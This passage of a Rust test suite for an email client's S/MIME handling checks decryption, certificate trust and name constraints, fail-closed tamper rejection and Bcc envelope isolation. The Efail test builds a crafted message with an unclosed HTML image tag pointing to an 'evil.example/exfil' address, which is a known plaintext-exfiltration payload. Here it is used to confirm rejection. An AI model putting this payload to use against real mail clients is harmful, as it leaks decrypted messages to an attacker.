    let enc_cek_len = oaep
        .encrypt(&OAEP_SHA256_MGF1SHA256, &cek16, &mut enc_cek, None)
        .unwrap()
        .len();
    enc_cek.truncate(enc_cek_len);
    let sha256_alg = der_algorithm_identifier(oid::SHA256, Some(&der_null())).unwrap();
    let mgf1_alg = der_algorithm_identifier(oid::MGF1, Some(&sha256_alg)).unwrap();
    let oaep_params = der_sequence(&[
        &der_context_explicit(0, &sha256_alg),
        &der_context_explicit(1, &mgf1_alg),
    ]);
    let ktri = der_sequence(&[
        &der_integer_u64(0),
        &der_sequence(&[&rsa_cert.issuer_der, &der_integer_unsigned(&rsa_cert.serial_bytes)]),
        &der_algorithm_identifier(oid::RSAES_OAEP, Some(&oaep_params)).unwrap(),
        &der_octet_string(&enc_cek),
    ]);
    let unbound = UnboundCipherKey::new(&AES_128, &cek16).unwrap();
    let enc = PaddedBlockEncryptingKey::cbc_pkcs7(unbound).unwrap();
    let mut ct = msg.to_vec();
    let ctx = enc.encrypt(&mut ct).unwrap();
    let iv = match ctx {
        aws_lc_rs::cipher::DecryptionContext::Iv128(v) => v.as_ref().to_vec(),
        _ => unreachable!(),
    };
    let eci = der_sequence(&[
        &der_oid_str(oid::DATA).unwrap(),
        &der_algorithm_identifier(oid::AES128_CBC, Some(&der_octet_string(&iv))).unwrap(),
        &der_context_implicit_primitive(0, &ct),
    ]);
    let ed_oaep = der_sequence(&[
        &der_oid_str(oid::ENVELOPED_DATA).unwrap(),
        &der_context_explicit(
            0,
            &der_sequence(&[&der_integer_u64(0), &der_set_of(vec![ktri]), &eci]),
        ),
    ]);
    let out = open_cms_content_info(
        &ed_oaep,
        None,
        &[(rsa_cert.clone(), Zeroizing::new(rsa_key.pkcs8().to_vec()))],
        &[],
    )
    .unwrap();
    assert!(matches!(out, CmsDecodeOutcome::Decrypted(pt) if pt == msg));

    // 3. RFC 5083 AuthEnvelopedData (AES-256-GCM) + tampered tag rejection
    let cek32 = [0x77u8; 32];
    let nonce12 = [0x11u8; 12];
    let gcm_key = LessSafeKey::new(UnboundKey::new(&AES_256_GCM, &cek32).unwrap());
    let mut gcm_buf = msg.to_vec();
    let tag = gcm_key
        .seal_in_place_separate_tag(Nonce::assume_unique_for_key(nonce12), Aad::empty(), &mut gcm_buf)
        .unwrap();
    let pkcs1 = rsa::Pkcs1PublicEncryptingKey::new(PublicEncryptingKey::from_der(&rsa_cert.spki_der).unwrap()).unwrap();
    let mut enc_cek32 = vec![0u8; pkcs1.ciphertext_size()];
    let len = pkcs1.encrypt(&cek32, &mut enc_cek32).unwrap().len();
    enc_cek32.truncate(len);
    let ktri32 = der_sequence(&[
        &der_integer_u64(0),
        &der_sequence(&[&rsa_cert.issuer_der, &der_integer_unsigned(&rsa_cert.serial_bytes)]),
        &der_algorithm_identifier(oid::RSA_ENCRYPTION, Some(&der_null())).unwrap(),
        &der_octet_string(&enc_cek32),
    ]);
    let gcm_params = der_sequence(&[&der_octet_string(&nonce12), &der_integer_u64(16)]);
    let aed_eci = der_sequence(&[
        &der_oid_str(oid::DATA).unwrap(),
        &der_algorithm_identifier(oid::AES256_GCM, Some(&gcm_params)).unwrap(),
        &der_context_implicit_primitive(0, &gcm_buf),
    ]);
    let aed = der_sequence(&[
        &der_oid_str(oid::AUTH_ENVELOPED_DATA).unwrap(),
        &der_context_explicit(
            0,
            &der_sequence(&[
                &der_integer_u64(0),
                &der_set_of(vec![ktri32.clone()]),
                &aed_eci,
                &der_octet_string(tag.as_ref()),
            ]),
        ),
    ]);
    let out = open_cms_content_info(
        &aed,
        None,
        &[(rsa_cert.clone(), Zeroizing::new(rsa_key.pkcs8().to_vec()))],
        &[],
    )
    .unwrap();
    assert!(matches!(out, CmsDecodeOutcome::Decrypted(pt) if pt == msg));

    // Tamper GCM tag -> must fail!
    let mut bad_tag = tag.as_ref().to_vec();
    bad_tag[0] ^= 0xFF;
    let bad_aed = der_sequence(&[
        &der_oid_str(oid::AUTH_ENVELOPED_DATA).unwrap(),
        &der_context_explicit(
            0,
            &der_sequence(&[
                &der_integer_u64(0),
                &der_set_of(vec![ktri32]),
                &aed_eci,
                &der_octet_string(&bad_tag),
            ]),
        ),
    ]);
    assert!(open_cms_content_info(
        &bad_aed,
        None,
        &[(rsa_cert.clone(), Zeroizing::new(rsa_key.pkcs8().to_vec()))],
        &[],
    )
    .is_err());

    // 4. Legacy 3DES-CBC EnvelopedData decrypt
    let cek24 = [0x33u8; 24];
    let iv8 = [0x55u8; 8];
    let ct_3des = encrypt_3des_cbc_for_test(&cek24, &iv8, msg);
    let mut enc_cek24 = vec![0u8; pkcs1.ciphertext_size()];
    let len = pkcs1.encrypt(&cek24, &mut enc_cek24).unwrap().len();
    enc_cek24.truncate(len);
    let ktri24 = der_sequence(&[
        &der_integer_u64(0),
        &der_sequence(&[&rsa_cert.issuer_der, &der_integer_unsigned(&rsa_cert.serial_bytes)]),
        &der_algorithm_identifier(oid::RSA_ENCRYPTION, Some(&der_null())).unwrap(),
        &der_octet_string(&enc_cek24),
    ]);
    let ed_3des = der_sequence(&[
        &der_oid_str(oid::ENVELOPED_DATA).unwrap(),
        &der_context_explicit(
            0,
            &der_sequence(&[
                &der_integer_u64(0),
                &der_set_of(vec![ktri24]),
                &der_sequence(&[
                    &der_oid_str(oid::DATA).unwrap(),
                    &der_algorithm_identifier(oid::DES_EDE3_CBC, Some(&der_octet_string(&iv8))).unwrap(),
                    &der_context_implicit_primitive(0, &ct_3des),
                ]),
            ]),
        ),
    ]);
    let out = open_cms_content_info(
        &ed_3des,
        None,
        &[(rsa_cert.clone(), Zeroizing::new(rsa_key.pkcs8().to_vec()))],
        &[],
    )
    .unwrap();
    assert!(matches!(out, CmsDecodeOutcome::Decrypted(pt) if pt == msg));

    // 5. RFC 3274 CompressedData
    let mut enc_zlib = ZlibEncoder::new(Vec::new(), Compression::default());
    enc_zlib.write_all(msg).unwrap();
    let compressed = enc_zlib.finish().unwrap();
    let cd = der_sequence(&[
        &der_oid_str(oid::COMPRESSED_DATA).unwrap(),
        &der_context_explicit(
            0,
            &der_sequence(&[
                &der_integer_u64(0),
                &der_algorithm_identifier(oid::ZLIB_COMPRESS, None).unwrap(),
                &der_sequence(&[
                    &der_oid_str(oid::DATA).unwrap(),
                    &der_context_explicit(0, &der_octet_string(&compressed)),
                ]),
            ]),
        ),
    ]);
    let out = open_cms_content_info(&cd, None, &[], &[]).unwrap();
    assert!(matches!(out, CmsDecodeOutcome::Decompressed(pt) if pt == msg));
}

// ---------------------------------------------------------------------------
// 4. Trust Validation, Name Constraints, Auto-Collection, Efail & Fail-Closed
// ---------------------------------------------------------------------------

#[test]
fn trust_checks_name_constraints_expired_distrust_and_email_fallback() {
    let pki = TestPki::new();
    // CA with NameConstraints permitting only example.org and excluding blocked@example.org
    let nc_ca_key = TestKey::generate_rsa();
    let nc_ca = build_test_cert(
        &CertSpec {
            cn: "Constrained CA",
            org: "Example",
            subject_email: None,
            san_emails: &[],
            smtp_utf8_emails: &[],
            serial: 50,
            not_before: pki.now - 3600,
            not_after: pki.now + 86_400 * 365,
            is_ca: true,
            path_len: Some(0),
            key_usage_bits: Some(0x04),
            eku_oids: None,
            permitted_rfc822: &["example.org", ".sub.example.org"],
            excluded_rfc822: &["blocked@example.org"],
        },
        &nc_ca_key,
        None,
    );

    let make_leaf = |email: &str, serial: u64, not_after: i64| {
        let key = TestKey::generate_rsa();
        build_test_cert(
            &CertSpec {
                cn: "User",
                org: "Example",
                subject_email: None,
                san_emails: &[email],
                smtp_utf8_emails: &[],
                serial,
                not_before: pki.now - 3600,
                not_after,
                is_ca: false,
                path_len: None,
                key_usage_bits: Some(0x80 | 0x20),
                eku_oids: Some(&[oid::EKU_EMAIL_PROTECTION]),
                permitted_rfc822: &[],
                excluded_rfc822: &[],
            },
            &key,
            Some((&nc_ca, &nc_ca_key)),
        )
    };

    let ctx = TrustContext {
        intermediates: &[],
        user_trusted_cas: std::slice::from_ref(&nc_ca),
        distrusted_fprs: &HashSet::new(),
        leaf_trust_state: CertificateTrustState::Default,
        now_secs: pki.now,
        use_os_trust: false,
    };

    // Permitted domain passes
    let ok_leaf = make_leaf("alice@example.org", 51, pki.now + 86_400);
    assert_eq!(
        verify_certificate(&ok_leaf, CertPurpose::Signing, Some("alice@example.org"), &ctx),
        ChainTrustOutcome::Trusted
    );
    // Permitted subdomain passes
    let sub_leaf = make_leaf("bob@mail.sub.example.org", 52, pki.now + 86_400);
    assert_eq!(
        verify_certificate(&sub_leaf, CertPurpose::Signing, Some("bob@mail.sub.example.org"), &ctx),
        ChainTrustOutcome::Trusted
    );
    // Outside permitted domain rejected!
    let bad_dom_leaf = make_leaf("eve@evil.example", 53, pki.now + 86_400);
    assert!(matches!(
        verify_certificate(&bad_dom_leaf, CertPurpose::Signing, Some("eve@evil.example"), &ctx),
        ChainTrustOutcome::InvalidUsage(_)
    ));
    // Excluded mailbox rejected!
    let excluded_leaf = make_leaf("blocked@example.org", 54, pki.now + 86_400);
    assert!(matches!(
        verify_certificate(&excluded_leaf, CertPurpose::Signing, Some("blocked@example.org"), &ctx),
        ChainTrustOutcome::InvalidUsage(_)
    ));
    // Expired cert returns Expired (amber warning)
    let exp_leaf = make_leaf("old@example.org", 55, pki.now - 10);
    assert!(matches!(
        verify_certificate(&exp_leaf, CertPurpose::Signing, Some("old@example.org"), &ctx),
        ChainTrustOutcome::Expired(_)
    ));
    // From mismatch returns EmailMismatch
    assert!(matches!(
        verify_certificate(&ok_leaf, CertPurpose::Signing, Some("spoof@example.org"), &ctx),
        ChainTrustOutcome::EmailMismatch { .. }
    ));
    // Explicit distrust overrides trusted CA
    let mut distrusted = HashSet::new();
    distrusted.insert(ok_leaf.sha256_fpr.clone());
    let distrust_ctx = TrustContext {
        distrusted_fprs: &distrusted,
        ..ctx
    };
    assert_eq!(
        verify_certificate(&ok_leaf, CertPurpose::Signing, Some("alice@example.org"), &distrust_ctx),
        ChainTrustOutcome::Distrusted
    );

    // RFC 8550 §4.4.2 Subject emailAddress fallback when SAN absent + SmtpUTF8Mailbox
    let fb_key = TestKey::generate_rsa();
    let fb_cert = build_test_cert(
        &CertSpec {
            cn: "Legacy",
            org: "Org",
            subject_email: Some("legacy@example.org"),
            san_emails: &[],
            smtp_utf8_emails: &[],
            serial: 56,
            not_before: pki.now - 3600,
            not_after: pki.now + 86_400,
            is_ca: false,
            path_len: None,
            key_usage_bits: Some(0x80),
            eku_oids: Some(&[oid::EKU_EMAIL_PROTECTION]),
            permitted_rfc822: &[],
            excluded_rfc822: &[],
        },
        &fb_key,
        Some((&nc_ca, &nc_ca_key)),
    );
    assert_eq!(fb_cert.effective_emails(), vec!["legacy@example.org"]);

    assert!(rfc822_constraint_matches(".corp.example", "u@a.corp.example"));
    assert!(!rfc822_constraint_matches(".corp.example", "u@corp.example"));
    assert!(rfc822_constraint_matches("corp.example", "u@corp.example"));
    assert!(rfc822_constraint_matches("ceo@corp.example", "CEO@corp.example"));
}

#[test]
fn auto_collection_efail_and_fail_closed_tampered_encrypted_signed() {
    let pki = TestPki::new();
    let dir = tempfile::tempdir().unwrap();
    let paths = test_paths(&dir);
    let creds = MemoryCreds::default();
    let conn = test_db();

    // Trust Root CA
    import_public_certificates(&conn, &pki.root_cert.der, true, pki.now).unwrap();

    // Alice has dual certs (signing + encryption)
    let (alice_sign, alice_sign_key) = pki.issue_rsa_leaf("Alice Sign", "alice@example.org", 60, 0x80);
    let (alice_enc, _alice_enc_key) = pki.issue_rsa_leaf("Alice Enc", "alice@example.org", 61, 0x20);
    // Bob is receiver
    let (bob_cert, bob_key) = pki.issue_rsa_leaf("Bob", "bob@example.org", 62, 0x80 | 0x20);
    let bob_p12 = build_test_p12(&[(&bob_cert, bob_key.pkcs8())], &[], "pw", false);
    import_pkcs12(&conn, &paths, &creds, &bob_p12, "pw", pki.now).unwrap();

    // 1. Alice sends a signed message bundling her dual encryption cert + intermediate CA
    let body = b"Content-Type: text/plain; charset=utf-8\r\n\r\nSigned message from Alice.\r\n";
    let (sig_der, micalg) = cms_sign_detached(
        body,
        &alice_sign,
        alice_sign_key.pkcs8(),
        &[alice_enc.clone(), pki.inter_cert.clone()],
        pki.now,
    )
    .unwrap();
    let signed_raw = [
        b"From: alice@example.org\r\nTo: bob@example.org\r\nSubject: Hi\r\n".as_slice(),
        &wrap_smime_signed_entity(body, &sig_der, micalg),
    ]
    .concat();

    // Tampered copy MUST NOT auto-collect anything!
    let tampered_raw = String::from_utf8(signed_raw.clone())
        .unwrap()
        .replace("Signed message from Alice.", "FORGED message from Mallory.")
        .into_bytes();
    let tampered_opened = BuiltinSmimeBackend
        .open_message(
            &conn,
            &paths,
            &creds,
            &tampered_raw,
            Some("alice@example.org"),
            None,
            true,
            false,
            pki.now,
        )
        .unwrap();
    assert!(matches!(tampered_opened.security.signature, SignatureState::Invalid(_)));
    assert_eq!(tampered_opened.security.collected_certs, 0);
    assert!(store::select_recipient_encryption_cert(&conn, "alice@example.org", pki.now, false).unwrap().is_none());

    // Valid copy verifies via intermediate CA (omitting EKU!) and auto-collects Alice's signing cert,
    // Alice's sibling encryption cert, AND the intermediate CA!
    let opened = BuiltinSmimeBackend
        .open_message(
            &conn,
            &paths,
            &creds,
            &signed_raw,
            Some("alice@example.org"),
            None,
            true,
            false,
            pki.now,
        )
        .unwrap();
    assert_eq!(opened.security.signature, SignatureState::ValidTrusted);
    assert_eq!(opened.security.collected_certs, 3);
    let selected_enc = store::select_recipient_encryption_cert(&conn, "alice@example.org", pki.now, false)
        .unwrap()
        .expect("Alice's collected encryption cert should be auto-selected");
    assert_eq!(selected_enc.sha256_fpr, alice_enc.sha256_fpr);

    // 2. Untrusted self-signed collected cert is NEVER auto-selected until user trusts it!
    let self_key = TestKey::generate_rsa();
    let self_cert = build_test_cert(
        &CertSpec {
            cn: "Self Signed",
            org: "None",
            subject_email: None,
            san_emails: &["self@example.org"],
            smtp_utf8_emails: &[],
            serial: 65,
            not_before: pki.now - 3600,
            not_after: pki.now + 86_400,
            is_ca: false,
            path_len: None,
            key_usage_bits: Some(0x80 | 0x20),
            eku_oids: Some(&[oid::EKU_EMAIL_PROTECTION]),
            permitted_rfc822: &[],
            excluded_rfc822: &[],
        },
        &self_key,
        None,
    );
    let (self_sig, self_mic) = cms_sign_detached(body, &self_cert, self_key.pkcs8(), &[], pki.now).unwrap();
    let self_raw = [
        b"From: self@example.org\r\nTo: bob@example.org\r\nSubject: Self\r\n".as_slice(),
        &wrap_smime_signed_entity(body, &self_sig, self_mic),
    ]
    .concat();
    let self_opened = BuiltinSmimeBackend
        .open_message(&conn, &paths, &creds, &self_raw, Some("self@example.org"), None, true, false, pki.now)
        .unwrap();
    assert_eq!(self_opened.security.signature, SignatureState::ValidUntrusted);
    assert!(store::select_recipient_encryption_cert(&conn, "self@example.org", pki.now, false).unwrap().is_none());
    // Once explicitly trusted by the user, it becomes selectable
    let self_id = self_opened.security.signer.unwrap().certificate_id.unwrap();
    store::set_trust_state(&conn, self_id, CertificateTrustState::Trusted).unwrap();
    assert!(store::select_recipient_encryption_cert(&conn, "self@example.org", pki.now, false).unwrap().is_some());

    // 3. Fail-closed: tampered inner signature inside encrypted S/MIME NEVER releases plaintext!
    let tampered_inner = String::from_utf8(wrap_smime_signed_entity(body, &sig_der, micalg))
        .unwrap()
        .replace("Signed message from Alice.", "TAMPERED INNER SECRET")
        .into_bytes();
    let env_tampered = cms_encrypt(&tampered_inner, &[&bob_cert]).unwrap();
    let raw_enc_tampered = [
        b"From: alice@example.org\r\nTo: bob@example.org\r\nSubject: Trap\r\n".as_slice(),
        &wrap_smime_enveloped_entity(&env_tampered),
    ]
    .concat();
    assert!(
        BuiltinSmimeBackend
            .open_message(&conn, &paths, &creds, &raw_enc_tampered, Some("alice@example.org"), None, true, false, pki.now)
            .is_err(),
        "tampered signature inside encrypted S/MIME must fail closed"
    );

    // 4. Efail partial-part protection: pkcs7-mime embedded inside multipart/mixed next to
    //    attacker HTML MUST NOT be decrypted!
    let good_env = cms_encrypt(body, &[&bob_cert]).unwrap();
    let efail_raw = format!(
        "From: mallory@evil.example\r\nTo: bob@example.org\r\nSubject: Efail\r\nContent-Type: multipart/mixed; boundary=\"efail\"\r\n\r\n--efail\r\nContent-Type: text/html\r\n\r\n<img src=\"https://evil.example/exfil?q=\r\n--efail\r\n{}\r\n--efail\r\nContent-Type: text/html\r\n\r\n\">\r\n--efail--\r\n",
        String::from_utf8_lossy(&wrap_smime_enveloped_entity(&good_env))
    );
    assert!(
        BuiltinSmimeBackend
            .open_message(&conn, &paths, &creds, efail_raw.as_bytes(), None, None, true, false, pki.now)
            .is_err(),
        "partial encrypted child part must never be unwrapped (Efail protection)"
    );
}

// ---------------------------------------------------------------------------
// 5. Split-Bcc Separate CMS Encryption & Zero Recipient Leakage
// ---------------------------------------------------------------------------

#[test]
fn split_bcc_separate_cms_envelopes_leak_zero_recipients() {
    let pki = TestPki::new();
    let dir = tempfile::tempdir().unwrap();
    let paths = test_paths(&dir);
    let creds = MemoryCreds::default();
    let conn = test_db();

    import_public_certificates(&conn, &pki.root_cert.der, true, pki.now).unwrap();
    import_public_certificates(&conn, &pki.inter_cert.der, false, pki.now).unwrap();

    let (alice_cert, alice_key) = pki.issue_rsa_leaf("Alice", "alice@example.org", 70, 0x80 | 0x20);
    let (bob_cert, bob_key) = pki.issue_rsa_leaf("Bob", "bob@example.org", 71, 0x80 | 0x20);
    let (carol_cert, carol_key) = pki.issue_rsa_leaf("Carol", "carol@example.org", 72, 0x80 | 0x20);
    let (dave_cert, dave_key) = pki.issue_rsa_leaf("Dave", "dave@example.org", 73, 0x80 | 0x20);
    let (erin_cert, erin_key) = pki.issue_ec_leaf("Erin", "erin@example.org", 74, oid::SECP256R1);

    let alice_p12 = build_test_p12(&[(&alice_cert, alice_key.pkcs8())], &[&pki.inter_cert], "pw", false);
    import_pkcs12(&conn, &paths, &creds, &alice_p12, "pw", pki.now).unwrap();
    for c in [&bob_cert, &carol_cert, &dave_cert, &erin_cert] {
        import_public_certificates(&conn, &c.der, false, pki.now).unwrap();
    }

    let raw = b"From: alice@example.org\r\nTo: bob@example.org\r\nCc: carol@example.org\r\nBcc: dave@example.org, erin@example.org\r\nSubject: Confidential Board Update\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nSecret board numbers.\r\n";

    let plan = OutgoingSecurityPlan {
        protocol: SecurityProtocol::Smime,
        sign: true,
        encrypt: true,
        sender_email: "alice@example.org".into(),
        smime_signing_cert: alice_cert.sha256_fpr.clone(),
        smime_encryption_cert: alice_cert.sha256_fpr.clone(),
        ..Default::default()
    };
    let to_cc = vec![
        Address { name: None, email: "bob@example.org".into() },
        Address { name: None, email: "carol@example.org".into() },
    ];
    let bcc = vec![
        Address { name: None, email: "dave@example.org".into() },
        Address { name: None, email: "erin@example.org".into() },
    ];

    let protected = BuiltinSmimeBackend
        .protect(&conn, &paths, &creds, raw, &plan, &to_cc, &bcc, false, pki.now)
        .unwrap();

    assert_eq!(protected.bcc_deliveries.len(), 2);

    // Helper to count CMS RecipientInfos in an enveloped RFC 5322 message
    let count_recipient_infos = |msg: &[u8]| -> usize {
        let parsed = mail_parser::MessageParser::default().parse(msg).unwrap();
        let cms = parsed.parts[0].contents();
        let mut r = Asn1Reader::new(cms);
        let mut ci = r.read_sequence().unwrap();
        let _ = ci.read_oid().unwrap();
        let ctx = ci.read_tlv().unwrap();
        let mut ed = ctx.reader(2).read_sequence().unwrap();
        let _ver = ed.read_u64().unwrap();
        let mut ris = ed.read_set().unwrap();
        let mut count = 0;
        while !ris.is_empty() {
            let _ = ris.read_tlv().unwrap();
            count += 1;
        }
        count
    };

    // Primary envelope has EXACTLY 3 RecipientInfos: Alice (Sent copy) + Bob (To) + Carol (Cc)
    assert_eq!(count_recipient_infos(&protected.primary_raw), 3);

    // Helper to attempt decryption as a specific actor
    let decrypt_as = |msg: &[u8], cert: &ParsedCert, key: &TestKey| -> Result<crate::mail_security::OpenedMessage> {
        let d = tempfile::tempdir().unwrap();
        let p = test_paths(&d);
        let cr = MemoryCreds::default();
        let c = test_db();
        import_public_certificates(&c, &pki.root_cert.der, true, pki.now).unwrap();
        let p12 = build_test_p12(&[(cert, key.pkcs8())], &[], "x", false);
        import_pkcs12(&c, &p, &cr, &p12, "x", pki.now).unwrap();
        BuiltinSmimeBackend.open_message(&c, &p, &cr, msg, Some("alice@example.org"), None, true, false, pki.now)
    };

    // Alice, Bob, and Carol CAN decrypt primary_raw and verify Alice's signature!
    for (cert, key) in [(&alice_cert, &alice_key), (&bob_cert, &bob_key), (&carol_cert, &carol_key)] {
        let opened = decrypt_as(&protected.primary_raw, cert, key).unwrap();
        assert_eq!(opened.security.encryption, EncryptionState::Decrypted);
        assert_eq!(opened.security.signature, SignatureState::ValidTrusted);
        assert!(opened.text.contains("Secret board numbers."));
    }
    // Dave and Erin CANNOT decrypt primary_raw!
    assert!(decrypt_as(&protected.primary_raw, &dave_cert, &dave_key).is_err());
    assert!(decrypt_as(&protected.primary_raw, &erin_cert, &erin_key).is_err());

    // Each Bcc delivery has EXACTLY 1 RecipientInfo, no Bcc: header, and ONLY that Bcc can decrypt it!
    let dave_del = &protected.bcc_deliveries[0];
    let erin_del = &protected.bcc_deliveries[1];
    assert_eq!(dave_del.recipient.email, "dave@example.org");
    assert_eq!(erin_del.recipient.email, "erin@example.org");
    assert_eq!(count_recipient_infos(&dave_del.raw), 1);
    assert_eq!(count_recipient_infos(&erin_del.raw), 1);
    assert!(!String::from_utf8_lossy(&dave_del.raw).contains("Bcc:"));
    assert!(!String::from_utf8_lossy(&erin_del.raw).contains("Bcc:"));

    // Dave decrypts Dave's envelope; nobody else can!
    let dave_opened = decrypt_as(&dave_del.raw, &dave_cert, &dave_key).unwrap();
    assert_eq!(dave_opened.security.signature, SignatureState::ValidTrusted);
    assert!(dave_opened.text.contains("Secret board numbers."));
    assert!(decrypt_as(&dave_del.raw, &alice_cert, &alice_key).is_err());
    assert!(decrypt_as(&dave_del.raw, &bob_cert, &bob_key).is_err());
    assert!(decrypt_as(&dave_del.raw, &erin_cert, &erin_key).is_err());

    // Erin (ECDH P-256!) decrypts Erin's envelope; nobody else can!
    let erin_opened = decrypt_as(&erin_del.raw, &erin_cert, &erin_key).unwrap();
    assert_eq!(erin_opened.security.signature, SignatureState::ValidTrusted);
    assert!(erin_opened.text.contains("Secret board numbers."));
    assert!(decrypt_as(&erin_del.raw, &dave_cert, &dave_key).is_err());

    // Bcc-only message: primary_raw encrypted solely to Alice (for Sent copy) + independent Dave envelope!
    let bcc_only_raw = b"From: alice@example.org\r\nBcc: dave@example.org\r\nSubject: Bcc Only\r\nContent-Type: text/plain\r\n\r\nHidden only.\r\n";
    let bcc_only = BuiltinSmimeBackend
        .protect(&conn, &paths, &creds, bcc_only_raw, &plan, &[], &[bcc[0].clone()], false, pki.now)
        .unwrap();
    assert_eq!(count_recipient_infos(&bcc_only.primary_raw), 1);
    assert_eq!(bcc_only.bcc_deliveries.len(), 1);
    assert!(decrypt_as(&bcc_only.primary_raw, &alice_cert, &alice_key).is_ok());
    assert!(decrypt_as(&bcc_only.primary_raw, &dave_cert, &dave_key).is_err());
    assert!(decrypt_as(&bcc_only.bcc_deliveries[0].raw, &dave_cert, &dave_key).is_ok());
}

#[tokio::test]
async fn core_end_to_end_smime_import_protect_and_open_with_os_trust() {
    use crate::Core;
    use crate::mail_security::{IdentitySecurity, MailSecurity, SmimeIdentityPolicy};
    use crate::models::{QueueSendArgs, SaveDraftArgs};
    use std::collections::BTreeMap;

    let pki = TestPki::new();
    let dir = tempfile::tempdir().unwrap();
    let core = Core::start_mail_ui_with_credentials(
        Paths::for_tests(dir.path()),
        std::sync::Arc::new(MemoryCreds::default()),
    )
    .await
    .unwrap();
    core.db
        .write(|conn| {
            conn.execute_batch(
                "INSERT INTO accounts
                    (id, email, provider, auth_kind, username, incoming_host, incoming_port,
                     smtp_host, smtp_port, created_at, mail_protocol, settings_json)
                 VALUES
                    (1, 'alice@example.org', 'generic', 'password', 'alice', 'imap.example.org', 993,
                     'smtp.example.org', 465, 0, 'imap',
                     '{\"connection\":{\"incomingSecurity\":\"tls\",\"smtpSecurity\":\"tls\"}}');
                 INSERT INTO folders (id, account_id, path, role)
                    VALUES (1, 1, 'Drafts', 'drafts'), (2, 1, 'INBOX', 'inbox'), (3, 1, 'Sent', 'sent');
                 INSERT INTO sender_identities
                    (account_id, email, display_name, is_primary, is_provider_default,
                     verification_status, last_synced_at)
                 VALUES
                    (1, 'alice@example.org', 'Alice', 1, 1, 'accepted', 0);",
            )?;
            Ok(())
        })
        .await
        .unwrap();

    // 1. Import Enterprise Root CA + Alice personal .p12 + Bob & Dave recipient certs via Core APIs
    let ca_summary = core
        .import_smime_certificates(pki.root_cert.der.clone(), true)
        .await
        .unwrap();
    assert_eq!(ca_summary.ca_imported, 1);

    let (alice_cert, alice_key) =
        pki.issue_rsa_leaf("Alice Exec", "alice@example.org", 80, 0x80 | 0x20);
    let (bob_cert, _bob_key) =
        pki.issue_rsa_leaf("Bob Partner", "bob@example.org", 81, 0x80 | 0x20);
    let (dave_cert, _dave_key) =
        pki.issue_ec_leaf("Dave Counsel", "dave@example.org", 82, oid::SECP256R1);

    let alice_p12 = build_test_p12(
        &[(&alice_cert, alice_key.pkcs8())],
        &[&pki.inter_cert],
        "core-pass",
        false,
    );
    let p12_summary = core
        .import_smime_pkcs12(alice_p12, "core-pass".into())
        .await
        .unwrap();
    assert_eq!(p12_summary.personal_imported, 1);
    assert_eq!(p12_summary.matched_emails, vec!["alice@example.org"]);

    let mut recipients_pem = Vec::new();
    recipients_pem.extend_from_slice(&bob_cert.der);
    recipients_pem.extend_from_slice(&dave_cert.der);
    // Test importing DER individually
    core.import_smime_certificates(bob_cert.der.clone(), false)
        .await
        .unwrap();
    core.import_smime_certificates(dave_cert.der.clone(), false)
        .await
        .unwrap();

    // 2. Configure per-identity S/MIME policy on alice@example.org
    let mut identities = BTreeMap::new();
    identities.insert(
        "alice@example.org".to_owned(),
        IdentitySecurity {
            protocol: SecurityProtocol::Smime,
            smime: SmimeIdentityPolicy {
                signing_cert_fingerprint: alice_cert.sha256_fpr.clone(),
                encryption_cert_fingerprint: None,
                sign_by_default: true,
                require_encryption: true,
            },
            openpgp: Default::default(),
        },
    );
    core.set_mail_security(
        1,
        MailSecurity {
            identities,
            ..Default::default()
        },
    )
    .await
    .unwrap();

    // 3. Live composer readiness check passes with OS trust enabled
    let readiness = core
        .check_compose_security_readiness(
            1,
            "alice@example.org".into(),
            SecurityProtocol::Smime,
            true,
            true,
            vec![
                Address {
                    name: None,
                    email: "bob@example.org".into(),
                },
                Address {
                    name: None,
                    email: "dave@example.org".into(),
                },
            ],
        )
        .await
        .unwrap();
    assert!(readiness.can_send, "expected can_send, got: {readiness:?}");
    assert!(readiness.sender_ready);
    assert!(readiness.recipients.iter().all(|r| r.ready));

    // 4. Save draft with To + Bcc, queue_send (preflights + pins policy), and protect_draft
    let draft_id = core
        .save_draft(SaveDraftArgs {
            draft_id: None,
            account_id: 1,
            from: Some(Address {
                name: Some("Alice Exec".into()),
                email: "alice@example.org".into(),
            }),
            to: vec![Address {
                name: None,
                email: "bob@example.org".into(),
            }],
            cc: Vec::new(),
            bcc: vec![Address {
                name: None,
                email: "dave@example.org".into(),
            }],
            subject: "M&A Term Sheet".into(),
            body_text: "Strictly confidential acquisition terms.".into(),
            body_html: Some("<p>Strictly <b>confidential</b> acquisition terms.</p>".into()),
            mode: "new".into(),
            in_reply_to_message_id: None,
            in_reply_to_header: None,
            attachments: Vec::new(),
            request_read_receipt: false,
            importance: Default::default(),
            security_protocol: None,
            security_sign: None,
            security_encrypt: None,
        })
        .await
        .unwrap();

    core.queue_send(QueueSendArgs {
        draft_id,
        send_at: None,
        remind_at: None,
    })
    .await
    .unwrap();

    let raw_draft = b"From: Alice Exec <alice@example.org>\r\nTo: bob@example.org\r\nBcc: dave@example.org\r\nSubject: M&A Term Sheet\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Strictly <b>confidential</b> acquisition terms.</p>\r\n".to_vec();
    let protected = core
        .protect_draft(
            1,
            draft_id,
            raw_draft,
            vec![Address {
                name: None,
                email: "bob@example.org".into(),
            }],
            vec![Address {
                name: None,
                email: "dave@example.org".into(),
            }],
        )
        .await
        .unwrap();
    assert_eq!(protected.bcc_deliveries.len(), 1);
    assert_eq!(protected.bcc_deliveries[0].recipient.email, "dave@example.org");

    // 5. Alice can open her own Sent copy via Core::open_protected_raw (exercising use_os_trust = true)
    let opened = core
        .open_protected_raw(Some(1), &protected.primary_raw, true)
        .await
        .unwrap();
    assert_eq!(opened.security.protocol, SecurityProtocol::Smime);
    assert_eq!(opened.security.encryption, EncryptionState::Decrypted);
    assert_eq!(opened.security.signature, SignatureState::ValidTrusted);
    assert_eq!(
        opened.security.signer.as_ref().unwrap().email,
        "alice@example.org"
    );
    assert!(
        opened
            .html
            .as_deref()
            .unwrap_or_default()
            .contains("confidential")
    );

    // 6. Certificate listing, trust mutation, and deletion
    let certs = core.list_smime_certificates().await.unwrap();
    assert!(certs.len() >= 5);
    let bob_row = certs
        .iter()
        .find(|c| c.emails.contains(&"bob@example.org".to_owned()))
        .unwrap();
    core.set_smime_certificate_trust(bob_row.id, CertificateTrustState::Distrusted)
        .await
        .unwrap();
    let readiness_after_distrust = core
        .check_compose_security_readiness(
            1,
            "alice@example.org".into(),
            SecurityProtocol::Smime,
            true,
            true,
            vec![Address {
                name: None,
                email: "bob@example.org".into(),
            }],
        )
        .await
        .unwrap();
    assert!(
        !readiness_after_distrust.can_send,
        "distrusting Bob's cert must immediately block encryption readiness"
    );
